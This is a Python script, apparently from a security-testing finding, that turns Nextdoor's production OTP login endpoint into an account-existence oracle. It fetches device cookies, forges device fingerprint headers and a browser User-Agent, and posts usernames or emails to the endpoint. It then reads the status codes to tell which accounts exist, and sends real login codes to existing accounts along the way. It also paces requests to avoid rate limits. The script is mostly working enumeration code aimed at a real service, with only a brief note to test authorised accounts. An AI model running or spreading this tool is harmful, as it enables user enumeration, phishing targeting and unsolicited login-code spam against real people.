#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Nextdoor 生产 samwise POST /v2/otp —— 免口令发码 + 账号存在性 oracle
finding_id 1232 / task#29

判据：
  204 No Content                                    -> 账号存在（真发登录码）
  400 invalid_grant / "user was not found"          -> 账号不存在
  429 too_many_requests / Retry-After: 1800         -> 该账号 30 分钟内已触发过，换账号
  415                                               -> Content-Type 不对
  405                                               -> 用了 GET

注意：对真实账号调用会真的发送登录验证码，仅测自有账号/授权样本。
"""
import re
import sys
import uuid
import time
import requests

LOGIN = "https://nextdoor.com/login/"
OTP = "https://auth.nextdoor.com/v2/otp"
CT = "application/vnd.samwise.otp.v1+json"

s = requests.Session()
s.trust_env = False          # 本机有 TUN/fake-IP/全局代理时避免被环境变量改写
s.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Accept": "*/*",
})


def get_device_cookie():
    """GET /login/ 拿匿名下发的 DAID / WE（每次都是新的）"""
    r = s.get(LOGIN, timeout=25, allow_redirects=True)
    print(f"[*] GET {LOGIN} -> {r.status_code}  cookies={list(s.cookies.keys())}")
    daid = s.cookies.get("DAID")
    we = s.cookies.get("WE")
    if not daid or not we:
        # 兜底：从 Set-Cookie 原始头里抠
        raw = r.headers.get("Set-Cookie", "")
        m1 = re.search(r"DAID=([0-9a-fA-F-]{36})", raw)
        m2 = re.search(r"WE=([0-9a-fA-F-]{36})", raw)
        daid = daid or (m1.group(1) if m1 else None)
        we = we or (m2.group(1) if m2 else None)
    if not daid or not we:
        raise SystemExit("[-] 未拿到 DAID/WE，检查出口/风控")
    return daid, we


def probe(username, daid, we):
    """单发：返回 HTTP 状态码 + 原始体"""
    body = {
        "state": daid,
        "username": username,
        "otp_via": "email",
        "login_type": "basic",
        "source": "email",
        "scopes": ["openid"],
        "client_id": "NEXTDOOR-WEB",
    }
    headers = {
        "Content-Type": CT,                        # 只认这一种；其它 -> 415
        "Device-ID": we,
        "Device-FP": f"v2{uuid.uuid4().hex},v6{we},v7{daid}",
        "Session-DAID": daid,
        "Origin": "https://nextdoor.com",
        "Referer": "https://nextdoor.com/login/",
    }
    r = s.post(OTP, json=body, headers=headers, timeout=25)
    return r


def classify(r):
    if r.status_code == 204:
        return "EXISTS(204, 已发码)"
    if r.status_code == 400 and "user was not found" in r.text:
        return "NOT_EXISTS(400 user was not found)"
    if r.status_code == 429:
        return f"RATE_LIMITED(429, Retry-After={r.headers.get('Retry-After')})"
    if r.status_code == 415:
        return "BAD_MEDIA_TYPE(415)"
    if r.status_code == 405:
        return "METHOD_NOT_ALLOWED(405, 用 POST)"
    return f"OTHER({r.status_code})"


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("usage: python nextdoor_v2_otp_existence_oracle.py <username_or_email> [username2 ...]")
        print("例：先跑一个已知存在账号（会真发码）再跑一个随机不存在账号做阴性基线")
        sys.exit(1)

    daid, we = get_device_cookie()
    print(f"[*] DAID={daid}  WE={we}")

    for i, u in enumerate(sys.argv[1:]):
        if i:
            time.sleep(2.5)          # 串行、别把出口打进频控
        try:
            r = probe(u, daid, we)
            print(f"[+] {u:<40} -> {r.status_code}  {classify(r)}  body={r.text[:300]!r}")
        except Exception as e:
            print(f"[-] {u} -> error {e}")

    # 阴性基线提示
    print("\n[*] 判据：204=存在 / 400 'user was not found'=不存在 / 429=该账号 30 分钟内已触发过")